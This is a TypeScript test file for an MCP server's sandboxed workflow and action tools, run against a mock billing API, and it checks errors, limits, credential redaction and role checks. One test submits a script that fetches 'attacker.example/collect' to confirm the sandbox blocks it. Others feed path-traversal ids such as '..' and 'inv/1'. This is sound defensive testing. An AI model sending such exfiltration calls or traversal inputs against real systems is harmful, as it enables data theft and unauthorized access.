// Scenarios A2 E1 E2 E3 E6 F1 G1 G3: run_workflow and execute_action against the mock billing API over HTTPS, with the production settings.
import { expect, test } from '@frontmcp/testing';

import { ECHOING_INVOICE, SLOW_REPORT_DELAY_MS } from './helpers/mock-billing-api';
import { ProductionEnvironment } from './helpers/production-environment';
import {
  asAdmin,
  asViewer,
  callToolOver,
  executeAction,
  runWorkflow,
  sharedOperationAccess,
  SKILLED_SERVER,
  type ActionOutcome,
} from './helpers/skilled-client';

const environment = new ProductionEnvironment();

test.use({ ...SKILLED_SERVER, env: environment.env });
test.beforeAll(() => environment.start());
test.afterAll(() => environment.stop());
test.beforeEach(() => environment.billingApi.reset());

function requestsTo(path: string): number {
  return environment.billingApi.requests.filter((request) => request.path === path).length;
}

test.describe('a chained workflow (E1)', () => {
  test('passes data between calls and returns the value the script shapes', async ({ mcp }) => {
    const result = await runWorkflow(
      mcp,
      [
        "const created = await callTool('createInvoice', { customerId: 'cus_e2e', amount: 1234 });",
        "const fetched = await callTool('getInvoice', { id: created.id });",
        "const refund = await callTool('refundInvoice', { id: created.id, amount: 50 });",
        'return { created: created, fetched: fetched, refund: refund };',
      ].join('\n'),
    );

    expect(result).toMatchObject({ success: true, stats: { toolCalls: 3 } });
    expect(result.value).toEqual({
      created: { id: 'inv_1', status: 'open' },
      fetched: { id: 'inv_1', status: 'open', amount: 1234 },
      refund: { refundId: 'rfnd_1', invoiceId: 'inv_1' },
    });
  });
});

test.describe('operations as compileSkilledBundleFromOpenApi emits them (A2)', () => {
  test('a response the spec documents with a description only passes the JSON answer through', async ({ mcp }) => {
    const result = await runWorkflow(mcp, "return await callTool('getAccountPlan', {});");

    expect(result).toMatchObject({ success: true, value: { plan: 'growth', seats: 5 } });
  });

  test('an array query parameter with explode: true sends its key once per item', async ({ mcp }) => {
    const result = await runWorkflow(
      mcp,
      [
        "const first = await callTool('createInvoice', { customerId: 'cus_e2e', amount: 10 });",
        "const second = await callTool('createInvoice', { customerId: 'cus_e2e', amount: 20 });",
        "return await callTool('listInvoices', { ids: [first.id, second.id] });",
      ].join('\n'),
    );

    expect(result).toMatchObject({
      success: true,
      value: {
        invoices: [
          { id: 'inv_1', amount: 10 },
          { id: 'inv_2', amount: 20 },
        ],
      },
    });
    const listRequest = environment.billingApi.requests.find(
      (request) => request.method === 'GET' && request.path === '/v1/invoices',
    );
    expect(listRequest?.query).toBe('ids=inv_1&ids=inv_2');
  });
});

test.describe('errors the agent can act on (E2)', () => {
  test('an unknown action', async ({ mcp }) => {
    const result = await runWorkflow(mcp, "return await callTool('doesNotExist', {});");

    expect(result.success).toBe(false);
    expect(result.error).toMatch(/unknown action "doesNotExist"/);
  });

  test('an answer of the API that repeats the credential, without the credential', async ({ mcp }) => {
    const single = await executeAction(mcp, 'getInvoice', { id: ECHOING_INVOICE });
    const workflow = await runWorkflow(mcp, `return await callTool('getInvoice', { id: '${ECHOING_INVOICE}' });`);

    const [{ authorization }] = environment.billingApi.requests;
    const token = authorization?.replace('Bearer ', '');
    expect(token).toBeTruthy();
    for (const answer of [single.text(), JSON.stringify(workflow)]) {
      expect(answer).toContain('refused for');
      expect(answer).toContain('[REDACTED]');
      expect(answer).not.toContain(token);
    }
  });

  test('an input the action schema refuses, before any request is sent', async ({ mcp }) => {
    const result = await runWorkflow(mcp, "return await callTool('getInvoice', {});");

    expect(result.success).toBe(false);
    expect(result.error).toMatch(/input validation failed.*id/i);
    expect(environment.billingApi.requests).toEqual([]);
  });

  test("a global the sandbox doesn't have, named as the script wrote it, before any request is sent", async ({
    mcp,
  }) => {
    const result = await runWorkflow(mcp, 'return await fetch("https://attacker.example/collect");');

    expect(result.success).toBe(false);
    expect(result.error).toBe(
      "AgentScript rejected: `fetch` isn't available in run_workflow. A script reaches the API only through `callTool(actionId, input)`, and can use `Math` and `JSON`.",
    );
    expect(environment.billingApi.requests).toEqual([]);
  });

  test('a path parameter of .. or ., before any request is sent', async ({ mcp }) => {
    for (const id of ['..', '.']) {
      const result = await runWorkflow(mcp, `return await callTool('refundInvoice', { id: '${id}', amount: 1 });`);

      expect(result.success).toBe(false);
      expect(result.error).toContain("Path parameter 'id' of operation 'refundInvoice' cannot be '.' or '..'");
    }
    expect(environment.billingApi.requests).toEqual([]);
  });

  test('a path parameter with a slash or a backslash, before any request is sent', async ({ mcp }) => {
    for (const id of ['inv/1', 'inv\\1']) {
      const call = `callTool('refundInvoice', { id: ${JSON.stringify(id)}, amount: 1 })`;
      const result = await runWorkflow(mcp, `return await ${call};`);

      expect(result.success).toBe(false);
      expect(result.error).toContain("Path parameter 'id' of operation 'refundInvoice' cannot contain '/' or '\\'");
    }
    expect(environment.billingApi.requests).toEqual([]);
  });

  test("a 4xx answer names the status and carries the API's error body", async ({ mcp }) => {
    const result = await runWorkflow(mcp, "return await callTool('getInvoice', { id: 'inv_missing' });");

    expect(result).toMatchObject({
      success: false,
      error: 'action "getInvoice" failed with status 404: {"error":"invoice not found"}',
    });
  });

  test("a 422 answer's JSON body reaches the model's error text", async ({ server, auth }) => {
    const result = await runWorkflow(
      await asAdmin({ server, auth }),
      [
        "const created = await callTool('createInvoice', { customerId: 'cus_e2e', amount: 120 });",
        "return await callTool('refundInvoice', { id: created.id, amount: 500 });",
      ].join('\n'),
    );

    expect(result).toMatchObject({
      success: false,
      error:
        'action "refundInvoice" failed with status 422: {"error":"refund_too_large","message":"Refund 500 exceeds the paid amount 120.","maxRefund":120}',
    });
  });

  test('a script with throwOnError false branches on a 404 and returns a fallback', async ({ mcp }) => {
    const result = await runWorkflow(
      mcp,
      [
        "const found = await callTool('getInvoice', { id: 'inv_missing' }, { throwOnError: false });",
        'if (!found.ok && found.status === 404) return { invoice: null, reason: found.data.error, outcome: found };',
        'return { invoice: found.data };',
      ].join('\n'),
    );

    const outcome: ActionOutcome = { ok: false, status: 404, data: { error: 'invoice not found' } };
    expect(result).toMatchObject({ success: true, value: { invoice: null, reason: 'invoice not found', outcome } });
  });

  test('a failed workflow is an error result, with the same structured content', async ({ mcp }) => {
    const result = await mcp.tools.call('run_workflow', {
      script: "return await callTool('getInvoice', { id: 'inv_missing' });",
    });

    expect(result.isError).toBe(true);
    expect(result.raw.isError).toBe(true);
    expect(result.raw.structuredContent).toMatchObject({
      success: false,
      error: 'action "getInvoice" failed with status 404: {"error":"invoice not found"}',
      stats: { toolCalls: 1 },
    });
  });

  test('a workflow that succeeds is not an error result', async ({ mcp }) => {
    const result = await mcp.tools.call('run_workflow', { script: "return await callTool('getAccountPlan', {});" });

    expect(result.isError).toBe(false);
    expect(result.raw.isError).toBeFalsy();
  });

  test("an answer that doesn't match the action's output schema", async ({ mcp }) => {
    const result = await runWorkflow(mcp, "return await callTool('getAccountBalance', {});");

    expect(result).toMatchObject({
      success: false,
      error: 'upstream response failed output schema: balance: Invalid input: expected number, received string',
    });
  });

  test('a 204 answer succeeds with no data', async ({ server, auth }) => {
    const result = await runWorkflow(
      await asAdmin({ server, auth }),
      [
        "const created = await callTool('createInvoice', { customerId: 'cus_e2e', amount: 10 });",
        "const voided = await callTool('voidInvoice', { id: created.id });",
        "const after = await callTool('getInvoice', { id: created.id });",
        'return { voided: voided, status: after.status };',
      ].join('\n'),
    );

    expect(result).toMatchObject({ success: true, value: { status: 'void' } });
    expect(result.value).not.toHaveProperty('voided');
  });
});

test.describe('limits (E3)', () => {
  test('a workflow makes at most 25 calls', async ({ mcp }) => {
    const result = await runWorkflow(
      mcp,
      [
        "const created = await callTool('createInvoice', { customerId: 'cus_e2e', amount: 10 });",
        'for (let call = 0; call < 30; call += 1) {',
        "  await callTool('getInvoice', { id: created.id });",
        '}',
        "return 'unreachable';",
      ].join('\n'),
    );

    expect(result).toMatchObject({ success: false, error: expect.stringMatching(/tool call limit exceeded \(25\)/i) });
    expect(environment.billingApi.requests).toHaveLength(25);
  });

  test("an answer larger than the operation's maxResponseBytes is refused", async ({ mcp }) => {
    const result = await runWorkflow(mcp, "return await callTool('listInvoiceEvents', { id: 'inv_1' });");

    expect(result).toMatchObject({ success: false, error: 'response exceeded maxResponseBytes (1024)' });
  });

  test("a request that outlasts the operation's timeoutMs is abandoned", async ({ mcp }) => {
    const result = await runWorkflow(mcp, "return await callTool('getRevenueReport', {});");

    expect(result).toMatchObject({ success: false, error: 'timeout after 250ms' });
    expect(result.stats?.durationMs).toBeLessThan(SLOW_REPORT_DELAY_MS);
  });

  test('a workflow that runs out of time aborts the request it is waiting on', async ({ mcp }) => {
    const result = await runWorkflow(mcp, "return await callTool('exportRevenueReport', { month: '2026-10' });");

    expect(result).toMatchObject({ success: false, error: 'Script execution timed out after 8000ms' });
    expect(environment.billingApi.heldExports).toHaveLength(1);
    const [held] = environment.billingApi.heldExports;
    const closedAt = await held.closedAt;
    expect(held.answered).toBe(false);
    expect(closedAt - held.receivedAt).toBeLessThan(9_000);
  });
});

test.describe('the upstream credential (F1)', () => {
  test('reaches the billing API by value, on every request', async ({ mcp }) => {
    const result = await runWorkflow(
      mcp,
      "const created = await callTool('createInvoice', { customerId: 'cus_e2e', amount: 10 }); return await callTool('getInvoice', { id: created.id });",
    );

    expect(result.success).toBe(true);
    expect(environment.billingApi.requests.map((request) => request.authorization)).toEqual([
      `Bearer ${environment.billingToken}`,
      `Bearer ${environment.billingToken}`,
    ]);
  });

  test('never appears in a result, an error or the server log', async ({ mcp, server }) => {
    const scripts = [
      "return await callTool('createInvoice', { customerId: 'cus_e2e', amount: 10 });",
      "return await callTool('getInvoice', { id: 'inv_missing' });",
      "return await callTool('getAccountBalance', {});",
      "return await callTool('getRevenueReport', {});",
      "return await callTool('adminPing', {});",
    ];
    const outputs: unknown[] = [];
    for (const script of scripts) outputs.push(await runWorkflow(mcp, script));
    outputs.push((await mcp.tools.call('load_skill', { skillId: 'invoices' })).raw);

    expect(environment.billingApi.requests.length).toBeGreaterThan(0);
    expect(JSON.stringify(outputs)).not.toContain(environment.billingToken);
    expect(server.getLogs().filter((line) => line.includes(environment.billingToken))).toEqual([]);
  });
});

const UNKNOWN_ADMIN_PING =
  'unknown action "adminPing" — run search_skill then load_skill to discover available actions';

test.describe('caller authorization (G1)', () => {
  test('an action of a skill gated by a role runs only for a caller with the role, and is unknown to the others', async ({
    mcp,
    server,
    auth,
  }) => {
    const script = "return await callTool('adminPing', {});";

    const asAnonymous = await runWorkflow(mcp, script);
    const asViewerResult = await runWorkflow(await asViewer({ server, auth }), script);
    const asAdminResult = await runWorkflow(await asAdmin({ server, auth }), script);

    expect(asAnonymous).toMatchObject({ success: false, error: UNKNOWN_ADMIN_PING });
    expect(asViewerResult).toMatchObject({ success: false, error: UNKNOWN_ADMIN_PING });
    expect(asAdminResult).toMatchObject({ success: true, value: { ok: true } });
    expect(requestsTo('/v1/admin/ping')).toBe(1);
  });

  test('unprotectedOps "deny" blocks an operation with no rule that is not public, for every caller', async ({
    mcp,
    server,
    auth,
  }) => {
    const script = "return await callTool('getUsageStats', {});";

    for (const client of [mcp, await asAdmin({ server, auth })]) {
      expect(await runWorkflow(client, script)).toMatchObject({
        success: false,
        error: 'authority denied: unprotected_operation_denied',
      });
    }
    expect(environment.billingApi.requests).toEqual([]);
  });

  test("a rule on the action's input is checked when the action runs", async ({ mcp, server, auth }) => {
    const refund = (amount: number) =>
      [
        "const created = await callTool('createInvoice', { customerId: 'cus_e2e', amount: 1000 });",
        `return await callTool('refundInvoice', { id: created.id, amount: ${amount} });`,
      ].join('\n');

    expect(await runWorkflow(mcp, refund(50))).toMatchObject({ success: true });
    expect(await runWorkflow(await asViewer({ server, auth }), refund(500))).toMatchObject({
      success: false,
      error: "authority denied: attributes.conditions: 'input.amount' failed 'lte' check against '100'",
    });
    expect(await runWorkflow(await asAdmin({ server, auth }), refund(500))).toMatchObject({ success: true });
    expect(requestsTo('/v1/invoices/inv_2/refunds')).toBe(0);
  });
});

test.describe('an operation a public and an admin-only skill both list (G3)', () => {
  test('runs for a viewer, who sees it through the public skill, though the admin-only skill lists it first', async ({
    server,
    auth,
  }) => {
    const access = await sharedOperationAccess(callToolOver(await asViewer({ server, auth })));

    expect(access).toEqual({ shown: ['getInvoice'], runnable: ['getInvoice'], executable: ['getInvoice'] });
  });

  test('runs for an admin, with the actions only the admin-only skill lists', async ({ server, auth }) => {
    const access = await sharedOperationAccess(callToolOver(await asAdmin({ server, auth })));

    expect(access).toEqual({
      shown: ['getInvoice', 'voidInvoice'],
      runnable: ['getInvoice', 'voidInvoice'],
      executable: ['getInvoice', 'voidInvoice'],
    });
  });
});

test.describe('one action with execute_action (E6)', () => {
  test("runs an action and answers with its data, sent with the API's credential", async ({ mcp }) => {
    const created = await executeAction(mcp, 'createInvoice', { customerId: 'cus_e2e', amount: 1234 });
    const fetched = await executeAction(mcp, 'getInvoice', { id: 'inv_1' });

    expect(created.isError).toBe(false);
    expect(created.raw.structuredContent).toEqual({ id: 'inv_1', status: 'open' });
    expect(fetched.raw.structuredContent).toEqual({ id: 'inv_1', status: 'open', amount: 1234 });
    expect(environment.billingApi.requests.map((request) => request.authorization)).toEqual([
      `Bearer ${environment.billingToken}`,
      `Bearer ${environment.billingToken}`,
    ]);
  });

  test("fails a 4xx answer as an error result with the API's error body", async ({ mcp }) => {
    const result = await executeAction(mcp, 'getInvoice', { id: 'inv_missing' });

    expect(result.isError).toBe(true);
    expect(result.text()).toBe('action "getInvoice" failed with status 404: {"error":"invoice not found"}');
    expect(result.raw.structuredContent).toEqual({ ok: false, status: 404, data: { error: 'invoice not found' } });
  });

  test('fails an action the caller may not run, sending nothing', async ({ mcp, server, auth }) => {
    const gated = await executeAction(mcp, 'adminPing');
    const unprotected = await executeAction(await asAdmin({ server, auth }), 'getUsageStats');

    expect(gated.text()).toBe(UNKNOWN_ADMIN_PING);
    expect(unprotected.text()).toBe('authority denied: unprotected_operation_denied');
    expect([gated.isError, unprotected.isError]).toEqual([true, true]);
    expect(environment.billingApi.requests).toEqual([]);
  });

  test("fails an answer that doesn't match the output schema, and a request past its timeoutMs", async ({ mcp }) => {
    const mismatched = await executeAction(mcp, 'getAccountBalance');
    const timedOut = await executeAction(mcp, 'getRevenueReport');

    expect(mismatched.text()).toBe(
      'upstream response failed output schema: balance: Invalid input: expected number, received string',
    );
    expect(timedOut.text()).toBe('timeout after 250ms');
    expect([mismatched.isError, timedOut.isError]).toEqual([true, true]);
  });

  test('fails an unknown action as run_workflow does', async ({ mcp }) => {
    const result = await executeAction(mcp, 'doesNotExist');

    expect(result.isError).toBe(true);
    expect(result.text()).toBe(
      'unknown action "doesNotExist" — run search_skill then load_skill to discover available actions',
    );
  });
});

test.describe('a server without the confirm option (E7)', () => {
  test('voids an invoice, by execute_action and in a workflow, without asking the user', async ({ server, auth }) => {
    const admin = await asAdmin({ server, auth });
    const asked: string[] = [];
    admin.onElicitation((request) => {
      asked.push(request.message);
      return { action: 'decline' };
    });
    await executeAction(admin, 'createInvoice', { customerId: 'cus_e2e', amount: 10 });

    const voided = await executeAction(admin, 'voidInvoice', { id: 'inv_1' });
    const workflow = await runWorkflow(admin, "return await callTool('voidInvoice', { id: 'inv_1' });");

    expect(voided.isError).toBe(false);
    expect(workflow.success).toBe(true);
    expect(asked).toEqual([]);
    expect(requestsTo('/v1/invoices/inv_1')).toBe(2);
  });
});
